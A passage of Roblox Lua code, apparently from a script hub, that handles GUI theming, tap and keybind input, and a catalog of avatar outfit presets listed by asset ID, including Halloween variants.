	_G.__ExoticResetButtonPositions = nil
	_G.__ExoticGuiPositionsReset = false
	_G.__ExoticRoundPanelBackground = function(image, panel)
		local mask = Instance.new("CanvasGroup")
		mask.Name = "RoundedBackgroundMask"
		mask.Size = UDim2.fromScale(1, 1)
		mask.Position = UDim2.fromOffset(0, 0)
		mask.BackgroundTransparency = 1
		mask.BorderSizePixel = 0
		mask.GroupTransparency = 0
		mask.ZIndex = image.ZIndex
		mask.Parent = panel
		local panelCorner = panel:FindFirstChildOfClass("UICorner")
		local corner = Instance.new("UICorner", mask)
		corner.CornerRadius = panelCorner and panelCorner.CornerRadius or UDim.new(0, 16)
		local imageCorner = image:FindFirstChildOfClass("UICorner")
		if imageCorner then imageCorner:Destroy() end
		image.Parent = mask
	end
	_G.__ExoticFramePanelBackground = function(image, index, panel)
		if not image then return end
		image.ScaleType = Enum.ScaleType.Crop
		local idx = tonumber(index) or 1
		if idx == 1 then
			image.Size = UDim2.new(1.28, 0, 1, 0)
			image.Position = UDim2.new(-0.22, 0, 0, 0)
		else
			image.Size = UDim2.fromScale(1, 1)
			image.Position = UDim2.fromScale(0, 0)
		end
	end
	_G.__ExoticApplyMainBgFrame = function(image, index)
		pcall(_G.__ExoticFramePanelBackground, image, index, nil)
	end
	_G.__ExoticAddOriginalGui3Title = function(parent, panel)
	if parent then parent.Text = string.upper(tostring(panel or "AWOKEN")) end
	end
	function _L.clampOffsetsInsideViewport(scaleX, offsetX, scaleY, offsetY, width, height, sizeScale)
	local camera = workspace.CurrentCamera
	local vs = camera and camera.ViewportSize or Vector2.new(1920, 1080)
	if vs.X <= 0 or vs.Y <= 0 then return offsetX, offsetY end
	sizeScale = sizeScale or 1
	width = width * sizeScale
	height = height * sizeScale
	local minX = -vs.X * scaleX
	local maxX = vs.X * (1 - scaleX) - width
	local minY = -vs.Y * scaleY
	local maxY = vs.Y * (1 - scaleY) - height
	if maxX < minX then maxX = minX end
	if maxY < minY then maxY = minY end
	return math.clamp(offsetX, minX, maxX), math.clamp(offsetY, minY, maxY)
	end
	local function placeInsideViewport(gui, scaleX, offsetX, scaleY, offsetY, sizeScale)
	local width = gui.Size.X.Offset
	local height = gui.Size.Y.Offset
	local x, y = _L.clampOffsetsInsideViewport(scaleX, offsetX, scaleY, offsetY, width, height, sizeScale)
	gui.Position = UDim2.new(scaleX, x, scaleY, y)
	return x, y
	end
	_L.isScrollDragging = false
	function _L.attachCleanHubTap(btn, onTap)
	return false
	end
	local cleanTapStates = setmetatable({}, { __mode = "k" })
	_G.__ExoticTrackConn(UserInputService.InputChanged:Connect((function(inp)
	local states = cleanTapStates[inp]
	if not states then return end
	if inp.UserInputType ~= Enum.UserInputType.Touch and inp.UserInputType ~= Enum.UserInputType.MouseMovement then return end
	for _, state in ipairs(states) do
	if (inp.Position - state.tapStart).Magnitude > 12 then state.tapMoved = true end
	end
	end)))
	_G.__ExoticTrackConn(UserInputService.InputEnded:Connect(function(inp)
	local states = cleanTapStates[inp]
	if not states then return end
	cleanTapStates[inp] = nil
	for _, state in ipairs(states) do
	if not state.tapMoved and not _L.isScrollDragging then
	local scrollMoved = state.scroll and state.scrollCanvasAtStart
	and math.abs(state.scroll.CanvasPosition.Y - state.scrollCanvasAtStart) > 5
	if not scrollMoved then state.callback() end
	end
	end
	end))
	local function connectBtn(btn, callback)
	if _L.attachCleanHubTap(btn, callback) then return end
	btn.InputBegan:Connect(function(inp)
	if inp.UserInputType ~= Enum.UserInputType.Touch and inp.UserInputType ~= Enum.UserInputType.MouseButton1 then return end
	local activeScroll = Scroll
	local states = cleanTapStates[inp]
	if not states then states = {}; cleanTapStates[inp] = states end
	table.insert(states, {
	tapStart = inp.Position,
	tapMoved = false,
	scroll = activeScroll,
	scrollCanvasAtStart = activeScroll and activeScroll.CanvasPosition.Y or nil,
	callback = callback,
	})
	end)
	end
	_L.darkPalette = {
	["245,250,255"] = Color3.fromRGB(25, 31, 42),
	["235,245,255"] = Color3.fromRGB(31, 49, 70),
	["210,230,250"] = Color3.fromRGB(35, 57, 82),
	["190,220,250"] = Color3.fromRGB(55, 105, 160),
	["140,190,240"] = Color3.fromRGB(60, 135, 205),
	["80,160,255"] = Color3.fromRGB(38, 112, 205),
	["50,110,190"] = Color3.fromRGB(160, 205, 255),
	["80,130,200"] = Color3.fromRGB(165, 210, 255),
	["40,80,150"] = Color3.fromRGB(150, 200, 255),
	["30,90,200"] = Color3.fromRGB(130, 190, 255),
	["60,120,200"] = Color3.fromRGB(150, 205, 255),
	["100,140,200"] = Color3.fromRGB(165, 210, 255),
	}
	_L.GUI_WATCH_PROPERTIES = {"BackgroundColor3", "BorderColor3"}
	_L.TEXT_COLOR_PROPERTIES = {"BackgroundColor3", "TextColor3", "BorderColor3"}
	_L.TEXT_WATCH_PROPERTIES = {"TextColor3", "TextStrokeColor3", "TextStrokeTransparency"}
	local applyDarkPaletteTo
	_L.buttonThemeStates = setmetatable({}, {__mode = "k"})
	function _L.applyButtonTheme(instance)
	local owner = instance
	while owner and not owner:IsA("GuiButton") and not owner:GetAttribute("ExoticButtonThemeControl") do
	owner = owner.Parent
	end
	if not owner then return end
	local property = instance:IsA("UIStroke") and "Color"
		or instance:IsA("UIGradient") and "Color"
		or instance:IsA("GuiObject") and "BackgroundColor3"
	if not property then return end
	local state = _L.buttonThemeStates[instance]
	if not state then
	state = {}
	_L.buttonThemeStates[instance] = state
	_G.__ExoticTrackConn(instance:GetPropertyChangedSignal(property):Connect(function()
	_L.applyButtonTheme(instance)
	end))
	end
	if state.busy then return end
	local current = instance[property]
	if current == state.applied and state.theme == _G.__ExoticGuiTheme then return end
	if current ~= state.applied then state.original = current end
	local theme = _G.__ExoticGuiTheme
	local function tint(color)
	if theme ~= "GUI 2" and theme ~= "GUI 3" then return color end
	local brightness = math.max(color.R, color.G, color.B)
	local dark = theme == "GUI 2" and Color3.fromRGB(12, 24, 42) or Color3.fromRGB(43, 13, 17)
	local bright = theme == "GUI 2" and Color3.fromRGB(100, 175, 255) or Color3.fromRGB(246, 65, 77)
	return dark:Lerp(bright, brightness)
	end
	local result = state.original
	if instance:IsA("UIGradient") then
	if theme == "GUI 2" or theme == "GUI 3" then
	local points = {}
	for _, point in ipairs(result.Keypoints) do
	table.insert(points, ColorSequenceKeypoint.new(point.Time, tint(point.Value)))
	end
	result = ColorSequence.new(points)
	end
	else
	result = tint(result)
	end
	state.applied = result
	state.theme = theme
	if current ~= result then
	state.busy = true
	instance[property] = result
	state.busy = false
	end
	end
	applyDarkPaletteTo = (function(instance)
	if not instance then return end
	do _L.applyButtonTheme(instance) return end
	local colorProperties = nil
	if instance:IsA("TextLabel") or instance:IsA("TextButton") or instance:IsA("TextBox") then
	colorProperties = _L.TEXT_COLOR_PROPERTIES
	elseif instance:IsA("GuiObject") then
	colorProperties = _L.GUI_WATCH_PROPERTIES
	end
	if colorProperties then
	for _, property in ipairs(colorProperties) do
	local color = instance[property]
	local key = string.format("%d,%d,%d", math.floor(color.R * 255 + 0.5), math.floor(color.G * 255 + 0.5), math.floor(color.B * 255 + 0.5))
	if _L.darkPalette[key] then instance[property] = _L.darkPalette[key] end
	end
	end
	if instance:IsA("UIStroke") then
	local color = instance.Color
	local key = string.format("%d,%d,%d", math.floor(color.R * 255 + 0.5), math.floor(color.G * 255 + 0.5), math.floor(color.B * 255 + 0.5))
	if color.B > color.R + 12 and color.B >= color.G then instance.Color = Color3.fromRGB(0, 0, 0)
	elseif _L.darkPalette[key] then instance.Color = _L.darkPalette[key] end
	end
	if not _G.__ExoticModernGuiActive and not instance:GetAttribute("ExoticDarkPaletteWatched") then
	instance:SetAttribute("ExoticDarkPaletteWatched", true)
	local function watchProperty(property)
	_G.__ExoticTrackConn(instance:GetPropertyChangedSignal(property):Connect(function()
	applyDarkPaletteTo(instance)
	end))
	end
	if instance:IsA("UIStroke") then
	watchProperty("Color")
	elseif instance:IsA("GuiObject") then
	for _, property in ipairs(_L.GUI_WATCH_PROPERTIES) do watchProperty(property) end
	if instance:IsA("TextLabel") or instance:IsA("TextButton") or instance:IsA("TextBox") then
	for _, property in ipairs(_L.TEXT_WATCH_PROPERTIES) do watchProperty(property) end
	end
	end
	end
	_L.applyButtonTheme(instance)
	end)
	_G.__ExoticThemeRoots = {}
	local themeWalkCancels = setmetatable({}, { __mode = "k" })
	_G.__ExoticRegisterThemeRoot = (function(root)
	if not root then return end
	for _, savedRoot in ipairs(_G.__ExoticThemeRoots) do
	if savedRoot == root then return end
	end
	table.insert(_G.__ExoticThemeRoots, root)
	applyDarkPaletteTo(root)
	if themeWalkCancels[root] then themeWalkCancels[root]() end
	themeWalkCancels[root] = _G.__ExoticWalkDescendantsBatched(root, applyDarkPaletteTo, function()
	return root.Parent ~= nil
	end)
	_G.__ExoticTrackConn(root.DescendantAdded:Connect(applyDarkPaletteTo))
	end)
	_G.__ExoticApplyTheme = (function()
	for _, root in ipairs(_G.__ExoticThemeRoots) do
	if root and root.Parent then
	applyDarkPaletteTo(root)
	if themeWalkCancels[root] then themeWalkCancels[root]() end
	themeWalkCancels[root] = _G.__ExoticWalkDescendantsBatched(root, applyDarkPaletteTo, function()
	return root.Parent ~= nil
	end)
	end
	end
	end)
_G.__ExoticAddUnifiedPanelShade = function(parent, cornerRadius, zIndex)
	if not parent then return nil end
	for _, oldName in ipairs({"UnifiedBackgroundShade", "UnifiedPanelWhiteOutline", "UnifiedPanelWhiteGlow", "UnifiedPanelAccentOutline"}) do
		local old = parent:FindFirstChild(oldName)
		if old then old:Destroy() end
	end
	local shade = Instance.new("Frame")
	shade.Name = "UnifiedBackgroundShade"
	shade.Size = UDim2.fromScale(1, 1)
	shade.Position = UDim2.fromScale(0, 0)
	shade.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	shade.BackgroundTransparency = 0.52
	shade.BorderSizePixel = 0
	shade.Active = false
	shade.ZIndex = zIndex or 1
	shade.Parent = parent
	Instance.new("UICorner", shade).CornerRadius = UDim.new(0, cornerRadius or 16)
	local shadeGradient = Instance.new("UIGradient", shade)
	shadeGradient.Rotation = 90
	shadeGradient.Transparency = NumberSequence.new({
		NumberSequenceKeypoint.new(0, 0.22),
		NumberSequenceKeypoint.new(0.55, 0.32),
		NumberSequenceKeypoint.new(1, 0.42),
	})
	local outline = Instance.new("UIStroke")
	outline.Name = "UnifiedPanelAccentOutline"
	outline.Color = Color3.fromRGB(126, 71, 190)
	outline.Thickness = 1.4
	outline.Transparency = 0.32
	outline.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	outline.LineJoinMode = Enum.LineJoinMode.Round
	outline.Parent = parent
	return shade
end
	_L.gamepadInputTypes = {
	[Enum.UserInputType.Gamepad1] = true,
	[Enum.UserInputType.Gamepad2] = true,
	[Enum.UserInputType.Gamepad3] = true,
	[Enum.UserInputType.Gamepad4] = true,
	[Enum.UserInputType.Gamepad5] = true,
	[Enum.UserInputType.Gamepad6] = true,
	[Enum.UserInputType.Gamepad7] = true,
	[Enum.UserInputType.Gamepad8] = true,
	}
	local function isBindableInput(input)
	return input
	and input.KeyCode
	and input.KeyCode ~= Enum.KeyCode.Unknown
	and (input.UserInputType == Enum.UserInputType.Keyboard or _L.gamepadInputTypes[input.UserInputType])
	end
	function _L.isClearKeybindInput(input)
	return input
	and input.UserInputType == Enum.UserInputType.Keyboard
	and input.KeyCode == Enum.KeyCode.RightControl
	end
	_L.mouseButtonMap = {}
	_L.mouseButtonDisplay = {
	["MB3"] = "Mouse3",
	}
	pcall(function() _L.mouseButtonMap[Enum.UserInputType.MouseButton3] = "MB3" end)
	local function isMouseSideButton(input)
	return input and _L.mouseButtonMap[input.UserInputType] ~= nil
	end
	function _L.getMouseButtonBind(input)
	return _L.mouseButtonMap[input.UserInputType]
	end
	function _L.keybindDisplayName(key)
	if not key then return "-" end
	if type(key) == "string" then return _L.mouseButtonDisplay[key] or key end
	return tostring(key):match("KeyCode%.(.+)") or tostring(key)
	end
	local VIOLETTE_SKIN_SETS = {
	    ["T1"] = {
	        displayName = "Tenue 1",
	        hats = "17163576447",
	        hair = "",
	        headless = false,
	        korblox = "Off",
	        accessories = { 17163576447 },
	        clothing = { 18517930542, 13572825731 },
	    },
	    ["T2"] = {
	        displayName = "Tenue 2",
	        hats = "15625714011,15625910919",
	        hair = "",
	        headless = false,
	        korblox = "Off",
	        accessories = { 15625714011, 15625910919 },
	        clothing = { 140584202280207, 86970886981391 },
	    },
	    ["T3"] = {
	        displayName = "Tenue 3",
	        hats = "110695860265349,5644816041",
	        hair = "",
	        headless = false,
	        korblox = "Off",
	        accessories = { 110695860265349, 5644816041 },
	        clothing = { 127542925103240, 6475285676 },
	    },
	    ["T4"] = {
	        displayName = "Tenue 4",
	        hats = "15625714011,91864630618004,18473875856",
	        hair = "",
	        headless = false,
	        korblox = "Off",
	        accessories = { 15625714011, 91864630618004, 18473875856 },
	        clothing = { 138467256717912, 6475285676 },
	    },
	    ["T5"] = {
	        displayName = "Tenue 5",
	        hats = "117141606635719,88101962627986,11685171991",
	        hair = "",
	        headless = false,
	        korblox = "Off",
	        accessories = { 117141606635719, 88101962627986, 11685171991 },
	        clothing = { 14138181304, 117431351365360 },
	    },
	    ["1"] = {
	        displayName = "1",
	        hats = "1744060292,439945661,1125510,1029025",
	        hair = "",
	        headless = true,
	        korblox = "Right",
	        accessories = {
	            1744060292,
	            439945661,
	            1125510,
	            1029025,
	            11748356,
	            8465506143,
	            11444217173,
	        },
	        clothing = {
	            7424637509,
	            7689651773,
	        },
	    },
	    ["2"] = {
	        displayName = "2",
	        hats = "74891470",
	        hair = "16630147,6346833550,6594911228,6594919952,6823338112,7097747842",
	        headless = true,
	        korblox = "Right",
	        accessories = {
	            74891470,
	            16630147,
	            6346833550,
	            6594911228,
	            6594919952,
	            6823338112,
	            7097747842,
	        },
	        clothing = {
	            18423061209,
	            18423154566,
	        },
	    },
	    ["3"] = {
	        displayName = "3",
	        hats = "215718515,439945661",
	        hair = "7183785281",
	        headless = true,
	        korblox = "Right",
	        accessories = {
	            215718515,
	            439945661,
	            7183785281,
	        },
	        clothing = {
	            15998365201,
	            7689651773,
	        },
	    },
	    ["4"] = {
	        displayName = "4",
	        hats = "10159600649,439946249,17798262442,92482095662016",
	        hair = "139101716417676",
	        headless = true,
	        korblox = "Right",
	        accessories = {
	            10159600649,
	            439946249,
	            17798262442,
	            92482095662016,
	            139101716417676,
	            12490213797,
	        },
	        clothing = {
	            18766106994,
	            13925390578,
	        },
	    },
	    ["5"] = {
	        displayName = "5",
	        hats = "553970961,1744060292",
	        hair = "93268856876777",
	        headless = true,
	        korblox = "Right",
	        accessories = {
	            553970961,
	            1744060292,
	            93268856876777,
	        },
	        clothing = {
	            9478068776,
	            6348682339,
	        },
	    },
	    ["6"] = {
	        hats = "74891470,215718515,439945661,1016143686,1744060292,"
	            .. "10159600649,89012651581593,88365652378427",
	        hair = "126447390530523",
	        headless = true,
	        korblox = "Right",
	        accessories = {
	            74891470,
	            215718515,
	            439945661,
	            1016143686,
	            1744060292,
	            10159600649,
	            89012651581593,
	            126447390530523,
	        },
	        clothing = {
	            88032876921227,
	            108259950755140,
	        },
	        displayName = "6",
	    },
	    ["7"] = {
	        hats = "", hair = "111149505826763", headless = false, korblox = "Off",
	        accessories = { 111149505826763 }, clothing = { 9733132546, 101481154733615 },
	        displayName = "7",
	    },
	    ["8"] = {
	        hats = "", hair = "111149505826763", headless = false, korblox = "Off",
	        accessories = { 111149505826763 }, clothing = { 10796276786, 101481154733615 },
	        displayName = "8",
	    },
	    ["9"] = {
	        hats = "", hair = "111149505826763", headless = false, korblox = "Off",
	        accessories = { 111149505826763 }, clothing = { 8844377623, 101481154733615 },
	        displayName = "9",
	    },
	    ["10"] = {
	        hats = "", hair = "111149505826763", headless = false, korblox = "Off",
	        accessories = { 111149505826763 }, clothing = { 16107371158, 101481154733615 },
	        displayName = "10",
	    },
	    ["11"] = {
	        hats = "", hair = "111149505826763", headless = false, korblox = "Off",
	        accessories = { 111149505826763 }, clothing = { 15970848598, 101481154733615 },
	        displayName = "11",
	    },
	    ["12"] = {
	        hats = "", hair = "111149505826763", headless = false, korblox = "Off",
	        accessories = { 111149505826763 }, clothing = { 8844377623, 101481154733615 },
	        displayName = "12",
	    },
	    ["13"] = {
	        hats = "17274218093", hair = "", headless = false, korblox = "Off",
	        accessories = { 111553288808103, 17274218093, 17387240647 },
	        clothing = { 130666125397672, 91321960147976 },
	        displayName = "13",
	    },
	    ["14"] = {
	        hats = "127788745429250", hair = "", headless = false, korblox = "Off",
	        accessories = { 127788745429250, 143803235928952 },
	        clothing = { 77038549270215, 16717004839 },
	        displayName = "14",
	    },
	    ["15"] = {
	        hats = "8261840689", hair = "", headless = true, korblox = "Right",
	        accessories = { 8261840689 }, clothing = { 7884186381, 13063157758 },
	        displayName = "15",
	    },
	    ["16"] = {
	        hats = "91950080535908", hair = "96954292222783", headless = true, korblox = "Right",
	        accessories = { 91950080535908, 96954292222783, 17309352545, 132404403424262 },
	        clothing = { 9683332649, 13063157758 },
	        displayName = "16",
	    },
	    ["17"] = {
	        hats = "10997283529", hair = "", headless = true, korblox = "Off",
	        accessories = {
	            10997283529, 125085889448130,
	            115566893133129, 103980259507115, 109790632200416, 112532740065682, 120301257476322,
	        },
	        clothing = {},
	        displayName = "17",
	    },
	    ["18"] = {
	        hats = "125157548394108", hair = "", headless = false, korblox = "Off",
	        accessories = {
	            125157548394108, 123231522991173, 74827642361405,
	            115566893133129, 103980259507115, 109790632200416, 112532740065682, 120301257476322,
	        },
	        clothing = {},
	        displayName = "18",
	    },
	    ["19"] = {
	        hats = "136644276218918", hair = "", headless = false, korblox = "Off",
	        accessories = {
	            136644276218918, 132022106987543, 131740907052260,
	            115566893133129, 103980259507115, 109790632200416, 112532740065682, 120301257476322,
	        },
	        clothing = {},
	        displayName = "19",
	    },
	    ["20"] = {
	        hats = "119331031817124", hair = "", headless = true, korblox = "Off",
	        accessories = {
	            119331031817124, 84952305140948,
	            115566893133129, 103980259507115, 109790632200416, 112532740065682, 120301257476322,
	        },
	        clothing = {},
	        displayName = "20",
	    },
	    ["21"] = {
	        hats = "18902416696", hair = "", headless = true, korblox = "Off",
	        accessories = {
	            18902416696, 17739456422, 116750288839357, 12842417046, 122223069519702,
	            115566893133129, 103980259507115, 109790632200416, 112532740065682, 120301257476322,
	        },
	        clothing = {},
	        displayName = "21",
	    },
	    ["22"] = {
	        hats = "13935333090", hair = "", headless = false, korblox = "Off",
	        accessories = { 13935333090, 16110951997, 10632503818 },
	        clothing = {},
	        displayName = "22",
	    },
	    ["23"] = {
	        hats = "74891470", hair = "", headless = true, korblox = "Off",
	        accessories = { 74891470, 4390891467, 91274263831244, 128424248603010, 91151766440767, 17044638424 },
	        clothing = {},
	        displayName = "23",
	    },
	    ["24"] = {
	        hats = "76479271580913", hair = "", headless = true, korblox = "Right",
	        accessories = { 76479271580913, 1402432199, 140627490971265, 128912609563885, 17449551560, 5796531729, 139607718 },
	        clothing = {},
	        displayName = "24",
	    },
	    ["25"] = {
	        hats = "", hair = "", headless = false, korblox = "Both",
	        accessories = { 70414871864071, 14863917259, 133498027006138, 82277826177074 },
	        clothing = {},
	        displayName = "25",
	    },
	    ["26"] = {
	        displayName = "Halloween 1",
	        hats = "",
	        hair = "137816489423089",
	        head = 92670829478194,
	        headless = false,
	        korblox = "Off",
	        accessories = { 137816489423089 },
	        clothing = { 11411687887, 18509017923 },
	    },
	    ["27"] = {
	        displayName = "Halloween 2 (Only for girls)",
	        hats = "13662051809",
	        hair = "72207146497194",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            13662051809,
	            72207146497194,
	            97945688435935,
	            17705761232,
	            73795996211715,
	        },
	        clothing = {
	            80270201543495,
	            71323567783130,
	        },
	    },
	    ["28"] = {
	        displayName = "Halloween 3 (Only for boys)",
	        hats = "12100456942",
	        hair = "6505251102,7667524077,9119178128,9546276497,15370913338",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            12100456942,
	            6505251102,
	            7667524077,
	            9119178128,
	            9546276497,
	            15370913338,
	        },
	        clothing = {
	            7493861040,
	            7493682899,
	        },
	    },
	    ["29"] = {
	        displayName = "Halloween 4",
	        hats = "12882959150427,13674440667",
	        hair = "18452730988",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            12882959150427,
	            12483105503,
	            15798886714,
	            12609010661,
	            14960485308,
	            18452730988,
	            13674440667,
	        },
	        clothing = {
	            12398432826,
	            16345874006,
	        },
	    },
	    ["30"] = {
	        displayName = "Halloween 5 (Only for girls)",
	        hats = "",
	        hair = "18852627262",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            18852627262,
	            18960678027,
	        },
	        clothing = {
	            123047893800339,
	            97980416489541,
	        },
	    },
	    ["31"] = {
	        displayName = "Halloween 6",
	        hats = "131240389071985",
	        hair = "88350063335350,126130856838131",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            75903082647857,
	            109732902840536,
	            88350063335350,
	            126130856838131,
	            131240389071985,
	            69225884,
	        },
	        clothing = {
	            7491895299,
	            135519436423162,
	        },
	    },
	    ["32"] = {
	        displayName = "Halloween 7 (Only for girls)",
	        hats = "107482794036668,124471737365837",
	        hair = "91521942478796,120902864784380",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            797690518189490, -- kawaii angelic doll bangs in black
	            85571067100380, -- red lipstick for emo vampire girls
	            76678704905890, -- Cutest Little Vampire Dress Black
	            78738410008728, -- vampire black gothic bow spikey ruffled dress
	            110942934830080, -- 3.0 halloween vampire dress wings black & red
	            91521942478796, -- long straight dolly pigtails in black
	            120902864784380, -- dolly swept bang anime pigtails
	            107482794036668, -- kawaii black & red gloomy bear hairclip
	            124471737365837, -- Gothic Vkei black Red Lace Headdress
	        },
	        clothing = {
	            102600122623079, -- black socks pick me da hood vkei y2k pants
	            85491760902331, -- black cat halloween top set vkei moe evade
	        },
	    },
	    ["33"] = {
	        displayName = "Halloween 8",
	        hats = "117812965911665",
	        hair = "71172509811066",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            104775928591754, -- vampire cat cloak kawaii 3.0
	            18582391105, -- pv lashes
	            117970362893706, -- medical red and gold blood tear drops
	            128414560977613, -- Newsie Bangs Combo in Original Black
	            71172509811066, -- Straight Long Pigtails in Black
	            117812965911665, -- spider lily + red sakuras
	            9364222982, -- Black Off-Shoulder Puff Sleeves
	            124934069448214, -- gothic lace choker n cross 3.0 black red
	        },
	        clothing = {
	            18285676939, -- vamp pants
	            18291962919, -- i tried to leave him shirt
	        },
	    },
	    ["34"] = {
	        displayName = "Halloween 9",
	        hats = "109459709245296",
	        hair = "108057907822879",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            109459709245296, -- Classic Grunge Slasher Jason Hockey Mask
	            92708416808486, -- Brown Tie Necklace
	            108057907822879, -- Messy Teased Pigtails (Black)
	            83728028938556, -- Guantes Oscuros Semilargos (layered TShirt)
	            116859581552659, -- Blush Fashion Doll Denim Mini Skirt
	        },
	        clothing = {
	            71343586255975, -- Jason pants
	            74749318396084, -- jason shirt
	        },
	    },
	    ["35"] = {
	        displayName = "Halloween 10",
	        hats = "12332887309",
	        hair = "17856346542,79987302423598",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            18962081180, -- black doll button eyes
	            128725113481880, -- Coraline's Dragonfly Hair Clip
	            77116105285140, -- Coraline Bag w Key Portal Necklace
	            17856346542, -- short dark blue pixie bob hair
	            79987302423598, -- dark blue wispy short fairy haircut
	            12332887309, -- Yellow Hoodie Hood
	            15152505989, -- Halloween Holdable Doll
	            115403798916924, -- Wybe Halloween Holdable Doll
	        },
	        clothing = {
	            14978812146, -- coraline halloween pants
	            14736978938, -- matching coraline rain coat jacket shirt
	        },
	    },
	    ["36"] = {
	        displayName = "Halloween 11",
	        hats = "107149034772949",
	        hair = "98442947200069",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            98442947200069, -- Michael Myers Hair, Halloween (1978)
	            107149034772949, -- Michael Myers Mask, Halloween (1978)
	            88522661121854, -- Michael Myers Collar (Halloween) Navy Ver
	            103331193186283, -- Michael Myers Knife, Halloween (1978) (R6)
	        },
	        clothing = {
	            117521754551438, -- Michael Myers Navy - | Halloween 1978 pants
	            117440654176320, -- Michael Myers Navy + | Halloween 1978 shirt
	        },
	    },
	    ["37"] = {
	        displayName = "Halloween 12",
	        hats = "1360068971,11290193548",
	        hair = "113193350876840",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            13000426529, -- Fangs
	            113027081577778, -- face item, name unavailable
	            113193350876840, -- White & red heart shaped gothic long hair v1
	            1360068971, -- Red Iron Horns
	            11290193548, -- Lovely Nurse Hat - Blood
	            8531638230, -- Dark Chain and Spike Necklace 3.0
	        },
	        clothing = {
	            4712120158, -- white nurse suit pants
	            4712123211, -- white nurse suit sleeves
	        },
	    },
	    ["38"] = {
	        displayName = "26",
	        hats = "14374953581,123946546942649",
	        hair = "119060536381731",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            95749345328586, -- Soft dollette laced dress w bow white
	            119060536381731, -- long hime doll hair in brown
	            14374953581, -- White Lace Headband
	            123946546942649, -- White Silk Hair Bow w Lace & Cross
	            138040646568796, -- 3.0 Cute Ribbon Bow Necklace in White
	        },
	        clothing = {
	            79592585241668, -- angelic pants
	            18433215803, -- shirt
	        },
	    },
	    ["39"] = {
	        displayName = "27",
	        hats = "72903137528791,132972648685974",
	        hair = "129787915908926",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            129787915908926, -- vampire goth emo wispy long straight hair gray
	            72903137528791, -- Thorn Crown 3.0
	            132972648685974, -- hat, name unavailable
	            103646035681550, -- neck accessory, name unavailable
	            71416779191240, -- waist accessory, name unavailable
	        },
	        clothing = {
	            114909014493800, -- basic black pants
	            136021052946000, -- white vkei vampire shirt
	        },
	    },
	    ["40"] = {
	        displayName = "28",
	        hats = "6598332297",
	        hair = "93547753196756",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            12660565359, -- Off Shoulder Canvas Backpack
	            17355901854, -- sweet bunny bandaid in light pink
	            117825516420618, -- Newsie Bangs Combo in Original Black
	            11716912583, -- Black Earbuds
	            93547753196756, -- Cutesy Long Black Voluminous Pigtails
	            6598332297, -- Black Ruffle Hat
	        },
	        clothing = {
	            823175006146560, -- ripped pants
	            126288580015689, -- shirt
	        },
	    },
	    ["41"] = {
	        displayName = "29",
	        hats = "1191135761,113056370363852",
	        hair = "102108907789828",
	        headless = false,
	        korblox = "Off",
	        accessories = {
	            13489321109, -- Glasses
	            16491292288, -- super cute lashes
	            78062543593672, -- natural lashes
	            119532482624098, -- Super Super Happy Face (dusty rose)
	            124710562897689, -- Doll Eyelashes + Eyeliner
	            128414560977613, -- Newsie Bangs Combo in Original Black
	            102108907789828, -- hair, name unavailable
	            1191135761, -- Red Void Star
	            113056370363852, -- Bow + Cross Hairclips Black
	            132320850350454, -- neck accessory
	        },
	        clothing = {
	            13055678980, -- regular black dh y2k emo pick me cnp pants
	            12024210751, -- lana shirt
	        },
	    },
	}
	_L.HALLOWEEN_VIOLETTE_SKIN_SETS = {
		["26"] = VIOLETTE_SKIN_SETS["26"],
		["27"] = VIOLETTE_SKIN_SETS["27"],
		["28"] = VIOLETTE_SKIN_SETS["28"],
		["29"] = VIOLETTE_SKIN_SETS["29"],
		["30"] = VIOLETTE_SKIN_SETS["30"],
		["31"] = VIOLETTE_SKIN_SETS["31"],
		["32"] = VIOLETTE_SKIN_SETS["32"],
		["33"] = VIOLETTE_SKIN_SETS["33"],
		["34"] = VIOLETTE_SKIN_SETS["34"],
		["35"] = VIOLETTE_SKIN_SETS["35"],
		["36"] = VIOLETTE_SKIN_SETS["36"],
		["37"] = VIOLETTE_SKIN_SETS["37"],
	}
	VIOLETTE_SKIN_SETS["26"] = nil
	VIOLETTE_SKIN_SETS["27"] = nil
	VIOLETTE_SKIN_SETS["28"] = nil
	VIOLETTE_SKIN_SETS["29"] = nil
	VIOLETTE_SKIN_SETS["30"] = nil
	VIOLETTE_SKIN_SETS["31"] = nil
	VIOLETTE_SKIN_SETS["32"] = nil
	VIOLETTE_SKIN_SETS["33"] = nil
	VIOLETTE_SKIN_SETS["34"] = nil
	VIOLETTE_SKIN_SETS["35"] = nil
	VIOLETTE_SKIN_SETS["36"] = nil
	VIOLETTE_SKIN_SETS["37"] = nil
	_G.__ExoticHalloweenVioletteSkinSets = _L.HALLOWEEN_VIOLETTE_SKIN_SETS
	local function getVioletteSkinSet(mode)
		local key = tostring(mode or "1")
		local halloweenSkin = _L.HALLOWEEN_VIOLETTE_SKIN_SETS[key]
		if toggleStates["Halloween Mode"] == true and halloweenSkin then return halloweenSkin end
		return VIOLETTE_SKIN_SETS[key]
	end
	function _L.refreshVioletteSkinCatalog()
		local activeSets = {}
		local allKeys = {}
		local halloweenActive = toggleStates["Halloween Mode"] == true
		for key, skin in pairs(_L.HALLOWEEN_VIOLETTE_SKIN_SETS) do
			allKeys[key] = true
			if halloweenActive then
				activeSets[key] = skin
			end
		end
		allKeys["38"] = true
		allKeys["39"] = true
		allKeys["40"] = true
		allKeys["41"] = true
		if not halloweenActive then
			activeSets["38"] = VIOLETTE_SKIN_SETS["38"]
			activeSets["39"] = VIOLETTE_SKIN_SETS["39"]
			activeSets["40"] = VIOLETTE_SKIN_SETS["40"]
			activeSets["41"] = VIOLETTE_SKIN_SETS["41"]
		end
		local order = {}
		for key in pairs(allKeys) do table.insert(order, key) end
		table.sort(order, function(a, b)
			local numberA, numberB = tonumber(a), tonumber(b)
			if numberA and numberB then return numberA < numberB end
			if numberA then return true end
			if numberB then return false end
			return a < b
		end)
		_G._KawatanSkinSets = activeSets
